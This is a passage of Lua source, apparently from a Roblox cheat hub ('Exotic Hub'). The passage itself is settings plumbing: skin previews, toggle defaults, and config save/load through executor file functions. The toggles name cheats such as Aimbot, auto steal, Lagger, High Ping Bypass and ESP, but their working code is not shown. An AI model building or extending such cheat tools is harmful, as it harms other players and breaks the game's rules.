		_G._KawatanSkinSetOrder = order
		return activeSets
	end
	_L.refreshVioletteSkinCatalog()
	_G._KawatanSkinColor = _G._KawatanSkinColor or "1"
	_G.__AwokenSkinCatalog = function()
		local seen, list = {}, {}
		for key in pairs(VIOLETTE_SKIN_SETS) do seen[key] = true end
		for key in pairs(_L.HALLOWEEN_VIOLETTE_SKIN_SETS) do seen[key] = true end
		for key in pairs(seen) do
			local skin = getVioletteSkinSet(key)
			if skin then list[#list + 1] = { key = key, skin = skin } end
		end
		table.sort(list, function(a, b)
			local na, nb = tonumber(a.key), tonumber(b.key)
			if na and nb then return na < nb end
			if na then return true end
			if nb then return false end
			return a.key < b.key
		end)
		return list
	end
	do
		local assetProperties = {
			[11] = "Shirt", [12] = "Pants", [2] = "GraphicTShirt",
			[8] = "HatAccessory", [41] = "HairAccessory", [42] = "FaceAccessory",
			[43] = "NeckAccessory", [44] = "ShouldersAccessory", [45] = "FrontAccessory",
			[46] = "BackAccessory", [47] = "WaistAccessory", [64] = "TShirtAccessory",
			[65] = "ShirtAccessory", [66] = "PantsAccessory", [67] = "JacketAccessory",
			[68] = "SweaterAccessory", [69] = "ShortsAccessory", [70] = "LeftShoeAccessory",
			[71] = "RightShoeAccessory", [72] = "DressSkirtAccessory",
		}
		local function addPreviewAsset(description, assetId)
			local ok, info = pcall(function()
				return game:GetService("MarketplaceService"):GetProductInfo(assetId, Enum.InfoType.Asset)
			end)
			if not ok or not info then return end
			local property = assetProperties[tonumber(info.AssetTypeId)]
			if not property then return end
			if property == "Shirt" or property == "Pants" or property == "GraphicTShirt" then
				pcall(function() description[property] = assetId end)
			else
				local current = ""
				pcall(function() current = tostring(description[property] or "") end)
				pcall(function() description[property] = current == "" and tostring(assetId) or (current .. "," .. tostring(assetId)) end)
			end
		end
		_G._KawatanBuildSetDescription = function(setName)
			local skin = getVioletteSkinSet(setName)
			if not skin then return nil end
			local base
			pcall(function()
				local hum = Player.Character and Player.Character:FindFirstChildOfClass("Humanoid")
				if hum then base = hum:GetAppliedDescription() end
			end)
			local description = base and base:Clone() or Instance.new("HumanoidDescription")
			for _, property in ipairs({"HatAccessory", "HairAccessory", "FaceAccessory", "NeckAccessory", "ShouldersAccessory", "FrontAccessory", "BackAccessory", "WaistAccessory", "ShirtAccessory", "PantsAccessory", "JacketAccessory", "SweaterAccessory", "ShortsAccessory", "TShirtAccessory", "DressSkirtAccessory"}) do pcall(function() description[property] = "" end) end
			pcall(function() description.Shirt = 0; description.Pants = 0; description.GraphicTShirt = 0 end)
			pcall(function()
				description.HatAccessory = skin.hats or ""
				description.HairAccessory = skin.hair or ""
				if skin.head then description.Head = skin.head end
				if skin.face then description.Face = skin.face end
				for property, value in pairs(skin.scales or {}) do description[property] = value end
			end)
			for _, id in ipairs(skin.accessories or {}) do addPreviewAsset(description, id) end
			for _, id in ipairs(skin.clothing or {}) do addPreviewAsset(description, id) end
			return description
		end
	end
	local toggleDefaults = {}
	toggleDefaults["Intro Skip"] = false
	toggleDefaults["Inf Jump"] = false
	toggleDefaults["TP Down"] = false
	toggleDefaults["Auto TP Down"] = false
	toggleDefaults["Anti Ragdoll"] = false
	toggleDefaults["High Ping Normal"] = false
	toggleDefaults["High Ping Bypass"] = false
toggleDefaults["Ragdoll TP"] = false
toggleDefaults["Anti Void"] = false
	_G.__ExoticPanelScales = type(_G.__ExoticPanelScales) == "table" and _G.__ExoticPanelScales or { Bypass = 1, Lagger = 1, AntiLose = 1 }
	_G.__ExoticPanelsLocked = _G.__ExoticPanelsLocked == true
	toggleDefaults["No Player Collision"] = false
	toggleDefaults["Ragdoll Counter"] = false
	toggleDefaults["Medusa Counter"] = false
	toggleDefaults["Medusa Steal Delay"] = true
	toggleDefaults["White Tools"] = false
	toggleDefaults["Aimbot"] = false
	toggleDefaults["Anti Bat"] = false
	toggleDefaults["Hard Hit"] = false
	toggleDefaults["Perfect Hit"] = false
	toggleDefaults["Keybinds Panel"] = false
	toggleDefaults["Body Lock"] = false
	toggleDefaults["Mirror TP"] = false
	toggleDefaults["Autoplay"] = false
	toggleDefaults["Drop"] = false
	toggleDefaults["Auto Hit After Drop"] = false
	_G.__ExoticAutoAfterDropMode = "AIMBOT"
	toggleDefaults["High Ping Warning"] = true
	toggleDefaults["auto steal"] = false
	toggleDefaults["Ragdoll Steal"] = false
	toggleDefaults["Confuser"] = false
	toggleDefaults["Confuser On Steal"] = false
	toggleDefaults["Steal Bar"] = false
	toggleDefaults["ESP Players"] = false
	toggleDefaults["Player Tracers"] = false
	toggleDefaults["Anti Fling"] = false
	toggleDefaults["Show Buttons"] = false
	toggleDefaults["Lock Panel Positions"] = false
	_G.__ExoticHiddenQuickButtons = type(_G.__ExoticHiddenQuickButtons) == "table" and _G.__ExoticHiddenQuickButtons or {}
	toggleDefaults["Lock Buttons"] = false
	toggleDefaults["Show FPS"] = false -- panel removed permanently
	toggleDefaults["FPS Boost"] = false
	toggleDefaults["Optimizer"] = false
	toggleDefaults["Anti Lag"] = false
	toggleDefaults["Potato Graphics"] = false
	toggleDefaults["Vivid Graphics"] = false
	toggleDefaults["Saturated Colors"] = false
	toggleDefaults["Background Image"] = true -- Exotic menu art
	toggleDefaults["Lagger"] = false
	toggleDefaults["Speed Boost"] = false
	toggleDefaults["Toggle UI"] = true
	toggleDefaults["Auto Steal Speed"] = false
	toggleDefaults["Auto Carry Speed"] = false
	toggleDefaults["Carry Speed"] = false
	toggleDefaults["Unwalk"] = false
	toggleDefaults["Harder Hit Anim"] = false
	toggleDefaults["Animations"] = false
	toggleDefaults["Custom FOV"] = false
	toggleDefaults["Custom Font"] = true
toggleDefaults["Motion Blur"] = false
	toggleDefaults["Stretchz Res"] = false
	toggleDefaults["Sky Changer"] = false
	toggleDefaults["Purple Sky"] = false
	toggleDefaults["E01 Warning"] = false
	toggleDefaults["Awoken Custom Skins"] = false; toggleDefaults["__skinsRemoved"] = true
	toggleDefaults["Awoken Skin"] = false
	toggleDefaults["Headless Visual"] = false
	toggleDefaults["Korblox Visual"] = false
	toggleDefaults["Halloween Mode"] = false
	toggleDefaults["Anti Die"] = false
	toggleDefaults["Anti Lagger"] = false
	for k, v in pairs(toggleDefaults) do toggleStates[k] = v end
	_L.lastSavedConfigData = nil
	local pendingConfigData = nil
	_L.configSaveGeneration = 0
	function _L.flushConfig(data)
	if not data or data == _L.lastSavedConfigData then return end
	pcall(writefile, _L.CONFIG_FILE, data)
	_L.lastSavedConfigData = data
	end
	local function saveConfig()
	if not exoticRuntimeState.alive or _L.unloading then return end
	local lines = {}
	for name, state in pairs(toggleStates) do
	if not _L.transientToggles[name] then
	table.insert(lines, "T:" .. name .. "=" .. tostring(state))
	end
	end
	for name, state in pairs(_L.mobileShortcutStates) do
	table.insert(lines, "S:" .. name .. "=" .. tostring(state))
	end
	for name, state in pairs(_L.mobileBtnPlaced) do
	table.insert(lines, "B:" .. name .. "=" .. tostring(state))
	end
	for k, v in pairs(speedValues) do
	table.insert(lines, "V:" .. k .. "=" .. tostring(v))
	end
	for k, v in pairs(autoStealValues) do
	table.insert(lines, "A:" .. k .. "=" .. tostring(v))
	end
	for _, cs in ipairs(customSpeeds) do
	table.insert(lines, "C:" .. cs.name .. "=" .. cs.boost .. "," .. cs.steal)
	end
	if _G.__ExoticHub_Anims then
	for k, v in pairs(_G.__ExoticHub_Anims) do
	table.insert(lines, "N:" .. k .. "=" .. v)
	end
	end
	table.insert(lines, "M:selectedMode=" .. selectedMode)
	table.insert(lines, "M:normalCarryManual=" .. tostring(normalCarryManualOverride))
	table.insert(lines, "M:normalCarrySelected=" .. tostring(normalCarrySelected))
	table.insert(lines, "M:laggerCarryManual=" .. tostring(laggerCarryManualOverride))
	table.insert(lines, "M:laggerCarrySelected=" .. tostring(laggerCarrySelected))
	table.insert(lines, "M:optimizerMode=" .. tostring(_G.__optimizerMode or "V1"))
	table.insert(lines, "M:autoplayMode=Semi")
	table.insert(lines, "M:skyIndex=" .. (tostring(_G.__skyGetIndex and _G.__skyGetIndex() or 1)))
	table.insert(lines, "M:skyMode=" .. tostring(_G.__ExoticSkyChangerMode or "blue"))
	table.insert(lines, "M:violetteSkinMode=" .. tostring(violetteSkinMode))
table.insert(lines, "M:batSkinMode=" .. tostring(batSkinMode or "Default"))
	table.insert(lines, "M:batAimbotMode=" .. _L.aimModes[_L.aimChoice].mode)
	table.insert(lines, "M:batAimbotVersion=" .. tostring(_L.aimModes[_L.aimChoice].version))
	table.insert(lines, "M:bodyLockRange=" .. tostring(math.clamp(tonumber(_G.__ExoticBodyLockRange) or 20, 5, 100)))
	table.insert(lines, "M:katanaIndex=" .. (tostring(_G.__katanaGetIndex and _G.__katanaGetIndex() or 1)))
	table.insert(lines, "M:autoStealMode=" .. tostring(autoStealMode or "v1"))
	table.insert(lines, "M:speedMethod=AUTO")
	table.insert(lines, "M:speedEngine=V1")
	table.insert(lines, "M:carrySpeedMode=v2")
	table.insert(lines, "M:autoCarryMode=" .. ((_G.__ExoticAutoCarryMode == "SOFT") and "SOFT" or "NORMAL"))
	table.insert(lines, "M:dropMode=" .. ((_G.__ExoticDropMode == "Jump Drop") and "Jump Drop" or "Stand Drop"))
	table.insert(lines, "M:infJumpMode=" .. (_G.__ExoticInfJumpMode or "manual"))
	table.insert(lines, "M:panelVisible=" .. tostring(_G.__ExoticPanelVisible ~= false))
	table.insert(lines, "M:tabPosition=" .. tostring(_G.__ExoticTabPosition or "Top"))
	table.insert(lines, "M:batVersion=" .. tostring(math.clamp(math.floor(tonumber(_G.__batVersion) or 1), 1, 2)))
	table.insert(lines, "M:buttonsSize=" .. tostring(_G.__ExoticButtonsSize or 1))
	table.insert(lines, "M:buttonsShape=" .. tostring(_G.__ExoticButtonsShape or "Rectangle"))
	table.insert(lines, "M:tpBatV2Distance=3")
	if _G.__ExoticAnimationPreset then
	table.insert(lines, "M:animationPreset=" .. tostring(_G.__ExoticAnimationPreset))
	end
	table.insert(lines, "M:animationPackIndex=" .. tostring(math.clamp(math.floor(tonumber(_G.__ExoticAnimationPackIndex) or 1), 1, 13)))
	local animationConfigIds = type(_G.__ExoticCustomAnimationIds) == "table" and _G.__ExoticCustomAnimationIds or {}
	for _, animationSlot in ipairs({"idle", "walk", "run", "jump", "fall"}) do
		table.insert(lines, "M:animationCustom_" .. animationSlot .. "=" .. tostring(animationConfigIds[animationSlot] or ""))
	end
	table.insert(lines, "M:guiTheme=" .. tostring(_G.__ExoticGuiTheme or "GUI 1"))
	table.insert(lines, "M:customFont=" .. tostring(_G.ExoticFontChoice or "Default"))
	table.insert(lines, "M:themePrimary=" .. (_G.__ExoticThemePrimary or "BLACK"))
	table.insert(lines, "M:themeSecondary=" .. (_G.__ExoticThemeSecondary or "BLUE"))
	table.insert(lines, "M:autoGrabExpanded=" .. tostring(_G["_ExoticHub_UI_AutoGrabExpanded"] ~= false))
	table.insert(lines, "M:autoGrabBarScale=" .. tostring(_G["_ExoticHub_UI_AutoGrabBarScale"] or 1))
	table.insert(lines, "M:confuserSpeed=" .. tostring(_G.__ExoticConfuserSpeed or 50))
	if _G["_ExoticHub_UI_FpsMsPos"] then
		local p = _G["_ExoticHub_UI_FpsMsPos"]
		if p.x and p.y then table.insert(lines, "P:fpsMs=" .. math.floor(p.x) .. "," .. math.floor(p.y)) end
	end
	table.insert(lines, "M:stealDelayRadius=" .. tostring(autoStealValues.DelayRadius or 8))
	table.insert(lines, "M:stealStopPercent=" .. tostring(autoStealValues.StopPercent or 75))
	table.insert(lines, "M:autoGrabBarStyle=" .. tostring(_G["_ExoticHub_UI_AutoGrabBarStyle"] or "4"))
	table.insert(lines, "M:autoStealUiV1=V2")
	table.insert(lines, "M:purpleTitle=" .. ((_G["_ExoticHub_UI_PurpleTitle"] == "New") and "New" or "Default"))
	table.insert(lines, "M:titleAzure=V2")
	table.insert(lines, "M:titleGreen=V2")
	table.insert(lines, "M:titleHalloween=V2")
	for feat, key in pairs(FeatureKeybinds) do
	if key then
	local keyName
	if type(key) == "string" then
	keyName = key
	else
	keyName = tostring(key):match("KeyCode%.(.+)") or tostring(key)
	end
	table.insert(lines, "K:" .. feat .. "=" .. keyName)
	end
	end
	if _G["_ExoticHub_UI_MenuPos"] then
	local pos = _G["_ExoticHub_UI_MenuPos"]
	if pos.x and pos.y then
	table.insert(lines, "P:menuPos=" .. math.floor(pos.x) .. "," .. math.floor(pos.y))
	end
	end
	table.insert(lines, "M:introMusicIndex=" .. tostring(selectedIntroMusicIndex))
	table.insert(lines, "M:bgIndex=" .. tostring(_G["_ExoticHub_UI_BgIndex"] or 1))
	table.insert(lines, "M:menuLocked=" .. tostring(_G.__ExoticMenuLocked == true))
	do
		local ps = type(_G.__ExoticPanelScales) == "table" and _G.__ExoticPanelScales or {}
		table.insert(lines, "M:panelScaleBypass=" .. tostring(ps.Bypass or 1))
		table.insert(lines, "M:panelScaleLagger=" .. tostring(ps.Lagger or 1))
		table.insert(lines, "M:panelScaleAntiLose=" .. tostring(ps.AntiLose or 1))
	end
	table.insert(lines, "M:panelsLocked=" .. tostring(_G.__ExoticPanelsLocked == true))
	table.insert(lines, "M:musicPanelOpen=" .. tostring(_G.__ExoticMusicPanelOpen == true))
	if typeof(_G.__ExoticQuickPanelOrigin) == "Vector2" then table.insert(lines, "M:quickPanelPos=" .. math.floor(_G.__ExoticQuickPanelOrigin.X) .. "," .. math.floor(_G.__ExoticQuickPanelOrigin.Y)) end
	table.insert(lines, "M:quickPanel=" .. tostring(_G.__ExoticQuickPanel == true))
	table.insert(lines, "M:quickBgIndex=" .. tostring(tonumber(_G.__ExoticQuickBgIndex) or 1))
	local hiddenQB = _G.__ExoticHiddenQuickButtons
	if type(hiddenQB) == "table" then
		local parts = {}
		for name, hid in pairs(hiddenQB) do if hid then table.insert(parts, tostring(name)) end end
		table.sort(parts)
		if #parts > 0 then table.insert(lines, "M:hiddenQuickButtons=" .. table.concat(parts, ",")) end
		if hiddenQB["AUTO PLAY"] == false then table.insert(lines, "M:shownQuickDefaultOff=AUTO PLAY") end
		if hiddenQB["CUSTOM SPEED"] == false then table.insert(lines, "M:shownQuickDefaultOff2=CUSTOM SPEED") end
	end
	table.insert(lines, "M:colorTheme=" .. tostring(_G["_ExoticHub_UI_ColorTheme"] or "purple"))
	table.insert(lines, "M:bgPicked=" .. ((_G["_ExoticHub_UI_BgPicked"] == true) and "1" or "0"))
	table.insert(lines, "M:bgUserPicked=" .. ((_G["_ExoticHub_UI_BgUserPicked"] == true) and "1" or "0"))
	table.insert(lines, "M:menuUi=" .. tostring(_G["_ExoticHub_UI_MenuUi"] or "1"))
	table.insert(lines, "M:menuStyle=" .. tostring(_G.__ExoticMenuStyle or "1"))
	if _G.__toggleBtn then
	table.insert(lines, "P:toggleBtn=" .. math.floor(_G.__toggleBtn.Position.X.Offset) .. "," .. math.floor(_G.__toggleBtn.Position.Y.Offset))
	end
	for name, pos in pairs(_L.mobileButtonPositions) do
	if pos.x and pos.y then
	local extra = ""
	if pos.xs and pos.ys then extra = ":" .. pos.xs .. ":" .. pos.ys end
	table.insert(lines, "P:mobileBtn_" .. name .. "=" .. math.floor(pos.x) .. "," .. math.floor(pos.y) .. extra)
	end
	end
	for name, pos in pairs(quickButtonPositions) do
	if pos.x and pos.y then
	table.insert(lines, "P:quickBtn_" .. name .. "=" .. math.floor(pos.x) .. "," .. math.floor(pos.y))
	end
	end
	if _G["_ExoticHub_UI_SpeedFramePos"] then
	local pos = _G["_ExoticHub_UI_SpeedFramePos"]
	if pos.x and pos.y then
	table.insert(lines, "P:speedFrame=" .. math.floor(pos.x) .. "," .. math.floor(pos.y))
	end
	end
	if _G["_ExoticHub_EnemyWidget_SaveHook"] then pcall(_G["_ExoticHub_EnemyWidget_SaveHook"]) end
	if _G["_ExoticHub_UI_EnemyWidgetPos"] then
	local pos = _G["_ExoticHub_UI_EnemyWidgetPos"]
	if pos.x and pos.y then
	table.insert(lines, "P:enemyWidget=" .. math.floor(pos.x) .. "," .. math.floor(pos.y))
	end
	end
	if _G["_ExoticHub_UI_AutoGrabBarPos"] then
	local pos = _G["_ExoticHub_UI_AutoGrabBarPos"]
	if pos.x and pos.y then
	table.insert(lines, "P:autoGrabBar=" .. math.floor(pos.x) .. "," .. math.floor(pos.y))
	end
	end
	if _G["_ExoticHub_UI_AutoGrabBarSize"] then
	table.insert(lines, "P:autoGrabBarSize=" .. tostring(_G["_ExoticHub_UI_AutoGrabBarSize"]))
	end
	if _G["_ExoticHub_UI_ModernMiniPos"] then
	local pos = _G["_ExoticHub_UI_ModernMiniPos"]
	if pos.x and pos.y then table.insert(lines, "P:modernMini=" .. math.floor(pos.x) .. "," .. math.floor(pos.y)) end
	end
	local data = table.concat(lines, "\n")
	if data == pendingConfigData then return end
	if data == _L.lastSavedConfigData then
		pendingConfigData = nil
		_G["_ExoticHub_UI_Data"] = data
		return
	end
	pendingConfigData = data
	_G["_ExoticHub_UI_Data"] = data
	_L.configSaveGeneration = _L.configSaveGeneration + 1
	local generation = _L.configSaveGeneration
	task.delay(0.15, function()
	if generation ~= _L.configSaveGeneration or pendingConfigData ~= data then return end
	pendingConfigData = nil
	_L.flushConfig(data)
	end)
	end
	_G.__ExoticSaveConfigNow = function()
		pcall(function()
			if pendingConfigData then
				_L.flushConfig(pendingConfigData)
				pendingConfigData = nil
			end
			saveConfig()
			if pendingConfigData then
				_L.flushConfig(pendingConfigData)
				pendingConfigData = nil
			end
		end)
	end
	_G.__ExoticTrackStopper(function()
	if pendingConfigData then _L.flushConfig(pendingConfigData); pendingConfigData = nil end
	end)
	local function deactivateOtherAimbots(keepName)
	local changed = false
	for _, name in ipairs({ "Aimbot", "TP Bat", "High Ping Normal", "High Ping Bypass" }) do
	if name ~= keepName and name ~= "TP Bat" and toggleStates[name] then
	toggleStates[name] = false
	changed = true
	local setter = toggleStateSetters[name]
	if setter then pcall(setter, false) end
	if FeaturePostToggle[name] then pcall(FeaturePostToggle[name], false) end
	end
	end
	if changed then saveConfig() end
	end
	function _L.deactivateBatExclusive(keepName)
	local changed = false
	for _, name in ipairs({ "Aimbot", "TP Bat", "High Ping Normal", "High Ping Bypass" }) do
	if name ~= keepName and name ~= "TP Bat" and toggleStates[name] then
	toggleStates[name] = false
	changed = true
	local setter = toggleStateSetters[name]
	if setter then pcall(setter, false) end
	if FeaturePostToggle[name] then pcall(FeaturePostToggle[name], false) end
	end
	end
	if changed then saveConfig() end
	end
	_G.__deactivateBatExclusive = _L.deactivateBatExclusive
	function _L.loadConfig()
	local data = nil
	local ok, result = pcall(readfile, _L.CONFIG_FILE)
	if ok and result and #result > 0 then
	data = result
	elseif _G["_ExoticHub_UI_Data"] and #_G["_ExoticHub_UI_Data"] > 0 then
	data = _G["_ExoticHub_UI_Data"]
	end
	if not data then return end
	for line in data:gmatch("[^\n]+") do
	local prefix = line:sub(1, 2)
	local rest = line:sub(3)
	local k, v = rest:match("([^=]+)=(.+)")
	if k and v then
	k = k:match("^%s*(.-)%s*$")
	v = v:match("^%s*(.-)%s*$")
	if prefix == "T:" and k == "Animaciones" then k = "Animations" end
	if prefix == "T:" and toggleStates[k] ~= nil and not _L.transientToggles[k] then
	toggleStates[k] = (v == "true") and k ~= "Halloween Mode"
	elseif prefix == "S:" then
	_L.mobileShortcutStates[k] = (v == "true")
	elseif prefix == "B:" then
	_L.mobileBtnPlaced[k] = (v == "true")
	elseif prefix == "V:" and speedValues[k] ~= nil then
	local num = tonumber(v)
	if num then
	speedValues[k] = num
	if k == "NormalBoost" then normalSpeed = num end
	if k == "NormalSteal" then carrySpeed = num end
	if k == "LaggerBoost" then laggerSpeed = num end
	end
	elseif prefix == "N:" then
	_G.__savedAnimations = _G.__savedAnimations or {}
	_G.__savedAnimations[k] = v
	elseif prefix == "M:" then
	if k == "introMusicIndex" then
	selectedIntroMusicIndex = math.clamp(tonumber(v) or 1, 1, 15)
	_G.__ExoticIntroMusicIndex = selectedIntroMusicIndex
	elseif k == "bgIndex" then
	_G["_ExoticHub_UI_BgIndex"] = math.clamp(tonumber(v) or 1, 1, 99)
	elseif k == "menuLocked" then
	_G.__ExoticMenuLocked = (v == "true" or v == true)
	elseif k == "panelScaleBypass" or k == "panelScaleLagger" or k == "panelScaleAntiLose" then
	_G.__ExoticPanelScales = type(_G.__ExoticPanelScales) == "table" and _G.__ExoticPanelScales or {}
	local key = (k == "panelScaleBypass" and "Bypass") or (k == "panelScaleLagger" and "Lagger") or "AntiLose"
	_G.__ExoticPanelScales[key] = math.clamp(tonumber(v) or 1, 0.6, 1.8)
	elseif k == "quickPanelPos" then
	local px, py = tostring(v):match("^(-?%d+),(-?%d+)$")
	if px and py then _G.__ExoticQuickPanelOrigin = Vector2.new(tonumber(px), tonumber(py)) end
	elseif k == "quickPanel" then
	_G.__ExoticQuickPanel = (v == "true")
	elseif k == "quickBgIndex" then
	_G.__ExoticQuickBgIndex = 7 -- Exotic button background #7
	elseif k == "musicPanelOpen" then
	_G.__ExoticMusicPanelOpen = (v == "true" or v == true)
	elseif k == "panelsLocked" then
	_G.__ExoticPanelsLocked = (v == "true" or v == true)
	elseif k == "hiddenQuickButtons" then
	local hidden = {}
	for name in tostring(v or ""):gmatch("[^,]+") do
		local n = name:match("^%s*(.-)%s*$")
		if n and n ~= "" then hidden[n] = true end
	end
	_G.__ExoticHiddenQuickButtons = hidden
	elseif k == "shownQuickDefaultOff" or k == "shownQuickDefaultOff2" then
	if type(_G.__ExoticHiddenQuickButtons) ~= "table" then _G.__ExoticHiddenQuickButtons = {} end
	_G.__ExoticHiddenQuickButtons[tostring(v)] = false
	elseif k == "colorTheme" then
	if v == "azure" or v == "purple" or v == "black" or v == "bw" or v == "green" or v == "blue" or v == "red" then
		_G["_ExoticHub_UI_ColorTheme"] = (v == "bw") and "black" or v
	end
	elseif k == "bgPicked" then
	_G["_ExoticHub_UI_BgPicked"] = (v == "1")
	elseif k == "bgUserPicked" then
	_G["_ExoticHub_UI_BgUserPicked"] = (v == "1")
	elseif k == "halloweenBgIndex" then
	local n = tonumber(v)
	if n then _G["_ExoticHub_UI_HalloweenBgIndex"] = math.clamp(n, 1, 99) end
	elseif k == "selectedMode" then
	if v == "Normal" or v == "Lagger" or v == "Desync" then selectedMode = v end
	elseif k == "normalCarryManual" then
	normalCarryManualOverride = (v == "true")
	elseif k == "normalCarrySelected" then
	normalCarrySelected = (v == "true")
	elseif k == "laggerCarryManual" then
	laggerCarryManualOverride = (v == "true")
	elseif k == "laggerCarrySelected" then
	laggerCarrySelected = (v == "true")
	elseif k == "autoplayMode" then
	_G.__autoplayMode = "Semi"
	elseif k == "skyIndex" then
	_G.__savedSkyIndex = tonumber(v)
	elseif k == "skyMode" then
	if v == "night" or v == "aurora" or v == "sunset" or v == "galaxy" or v == "cyber" or v == "sakura" or v == "bloodmoon" or v == "volcanic" or v == "vaporwave" or v == "toxic"
	or v == "blue" or v == "cherry" or v == "ocean" or v == "dusk" or v == "purple" then _G.__ExoticSkyChangerMode = v end
	elseif k == "katanaIndex" then
	_G.__savedKatanaIndex = tonumber(v)
	elseif k == "autoStealMode" then
		if v == "v4" or v == "V4" or v == "4" then
			autoStealMode = "v4"
		elseif v == "0.2" or v == "0.5" or v == "v02" then
			autoStealMode = "v02"
		elseif v == "v3" or v == "V3" or v == "3" or v == "half" then
			autoStealMode = "v3"
		elseif v == "v2" or v == "Semi" or v == "2" then
			autoStealMode = "v2"
		else
			autoStealMode = "v1"
		end
		_G.__ExoticAutoStealMode = autoStealMode
	elseif k == "speedEngine" then
	_G.__ExoticSpeedEngine = "V1"
	elseif k == "speedMethod" then
	-- locked to V1 speed cycle
	_G._RaVeSpeedMethod = "V1"
	carrySpeedMode = "v1"
	elseif k == "carrySpeedMode" then
	-- locked to V1 speed cycle
	carrySpeedMode = "v1"
	_G._RaVeSpeedMethod = "V1"
	elseif k == "optimizerMode" then
	if v == "V1" or v == "Normal" then _G.__optimizerMode = "V1"
	elseif v == "V2" or v == "Ultra" then _G.__optimizerMode = "V2"
	end
	elseif k == "autoCarryMode" then
	_G.__ExoticAutoCarryMode = (v == "SOFT") and "SOFT" or "NORMAL"
	elseif k == "dropMode" then
	_G.__ExoticDropMode = (v == "Jump Drop") and "Jump Drop" or "Stand Drop"
	elseif k == "infJumpMode" then
	local lv = string.lower(tostring(v or ""))
	if lv == "hold" then _G.__ExoticInfJumpMode = "hold"
	elseif lv == "manual" then _G.__ExoticInfJumpMode = "manual"
	end
	elseif k == "autoGrabExpanded" then
	_G["_ExoticHub_UI_AutoGrabExpanded"] = (v == "true")
	elseif k == "menuUi" then
	_G["_ExoticHub_UI_MenuUi"] = (v == "2") and "2" or "1"
	elseif k == "menuStyle" then
	_G.__ExoticMenuStyle = (v == "2") and "2" or "1"
	elseif k == "autoGrabBarStyle" then
	_G["_ExoticHub_UI_AutoGrabBarStyle"] = "4"
	elseif k == "purpleTitle" then
	_G["_ExoticHub_UI_PurpleTitle"] = (v == "New") and "New" or "Default"
	elseif k == "titleAzure" then
	_G["_ExoticHub_UI_TitleVariant_azure"] = "V2"
	elseif k == "titleGreen" then
	_G["_ExoticHub_UI_TitleVariant_green"] = "V2"
	elseif k == "titleHalloween" then
	_G["_ExoticHub_UI_TitleVariant_halloween"] = "V2"
	elseif k == "autoStealUi" then
	elseif k == "autoStealUiV1" then
	_G["_ExoticHub_UI_AutoGrabSkin"] = "V2" -- fixed; toggled only via Steal category
	elseif k == "confuserSpeed" then
	_G.__ExoticConfuserSpeed = math.clamp(tonumber(v) or 50, 0, 500)
	elseif k == "stealDelayRadius" then
	autoStealValues.DelayRadius = math.clamp(tonumber(v) or 8, 0, 50)
	_G.__ExoticAutoStealDelayRadius = autoStealValues.DelayRadius
	elseif k == "stealStopPercent" then
	autoStealValues.StopPercent = math.clamp(tonumber(v) or 75, 1, 100)
	_G.__ExoticAutoStealStopPercent = autoStealValues.StopPercent
	elseif k == "autoGrabBarScale" then
	_G["_ExoticHub_UI_AutoGrabBarScale"] = math.clamp(tonumber(v) or 1, 0.6, 1.6)
	elseif k == "panelVisible" then
	_G.__ExoticPanelVisible = (v == "true")
	toggleStates["Toggle UI"] = _G.__ExoticPanelVisible
	elseif k == "tabPosition" then
	local tp = tostring(v or "Top")
	if tp == "Left" or tp == "Right" or tp == "Top" or tp == "Bottom" then
		_G.__ExoticTabPosition = tp
	else
		_G.__ExoticTabPosition = "Top"
	end
	elseif k == "themePrimary" then
	_G.__ExoticThemePrimary = "BLACK"
	elseif k == "themeSecondary" then
	_G.__ExoticThemeSecondary = "BLUE"
	elseif k == "buttonsSize" then
	local size = tonumber(v)
	if size and size == size and math.abs(size) < math.huge then
	_G.__ExoticButtonsSize = math.clamp(size, 0.5, 2)
	end
	elseif k == "guiScale" then
	local size = tonumber(v)
	if size and size == size and math.abs(size) < math.huge then
	_G.__ExoticGuiScale = math.clamp(size, 0.50, 1.50)
	end
	elseif k == "buttonsShape" then
	_G.__ExoticButtonsShape = (v == "Circle") and "Circle" or "Rectangle"
	elseif k == "violetteSkinMode" then
	violetteSkinMode = (VIOLETTE_SKIN_SETS[v]) and v or "1"
	elseif k == "batAimbotMode" then
	_G._AdaptBatMode = (v == "BYPASS") and "BYPASS" or "NORMAL"
	elseif k == "batAimbotVersion" then
	_G._AdaptBatVersion = (tonumber(v) == 3) and 3 or 2
	elseif k == "bodyLockRange" then
	_G.__ExoticBodyLockRange = math.clamp(tonumber(v) or 20, 5, 100)
	elseif k == "batSkinMode" then
		local validBatSkinModes = { ["Default"] = true, ["Abyss Blue"] = true, ["Venom Green"] = true, ["Royal Gold"] = true, ["Velvet Rose"] = true, ["Crimson Night"] = true, ["RGB"] = true }
		batSkinMode = "Default"
		elseif k == "batVersion" then
	_G.__batVersion = math.clamp(math.floor(tonumber(v) or 1), 1, 2)
	elseif k == "tpBatV2Distance" then
	_G.__tpBatV2Distance = 3
	elseif k == "animationPreset" then
	_G.__ExoticAnimationPreset = v
	local name = tostring(v or "")
	local lower = string.lower(name)
	local cleanPacks = { Off=1, Zombie=2, Ninja=3, Knight=4, Elder=5, Levitate=6, Astronaut=7, Pirate=8, Toy=9, Vampire=10, Werewolf=11, Rthro=12, Stylish=13 }
	if lower == "none" or lower == "off" then
		_G.__ExoticAnimationPackIndex = 1
		_G.__ExoticAnimationPackPreset = "Off"
	elseif cleanPacks[name] then
		_G.__ExoticAnimationPackIndex = cleanPacks[name]
		_G.__ExoticAnimationPackPreset = name
	end
	elseif k == "animationPackIndex" then
	_G.__ExoticAnimationPackIndex = math.clamp(math.floor(tonumber(v) or 1), 1, 13)
	elseif string.match(k or "", "^animationCustom_") then
	local animationSlot = string.match(k, "^animationCustom_(%a+)$")
	if animationSlot == "idle" or animationSlot == "walk" or animationSlot == "run" or animationSlot == "jump" or animationSlot == "fall" then
		local animationIds = type(_G.__ExoticCustomAnimationIds) == "table" and _G.__ExoticCustomAnimationIds or {}
		animationIds[animationSlot] = tostring(v):match("(%d+)") or ""
		_G.__ExoticCustomAnimationIds = animationIds
	end
	elseif k == "customFont" then
	_G.ExoticFontChoice = tostring(v or "Default")
	elseif k == "guiTheme" then
	_G.__ExoticGuiTheme = "GUI 1"
	end
	elseif prefix == "A:" and autoStealValues[k] ~= nil then
	local num = tonumber(v)
	if num then autoStealValues[k] = num end
	elseif prefix == "C:" then
	local boostStr, stealStr = v:match("([^,]+),([^,]+)")
	if boostStr and stealStr then
	table.insert(customSpeeds, { name = k, boost = tonumber(boostStr) or 59, steal = tonumber(stealStr) or 29 })
	end
	elseif prefix == "K:" then
	if _L.mouseButtonDisplay[v] then
	FeatureKeybinds[k] = v
	else
	local okKey, key = pcall(function() return Enum.KeyCode[v] end)
	if okKey then FeatureKeybinds[k] = key end
	end
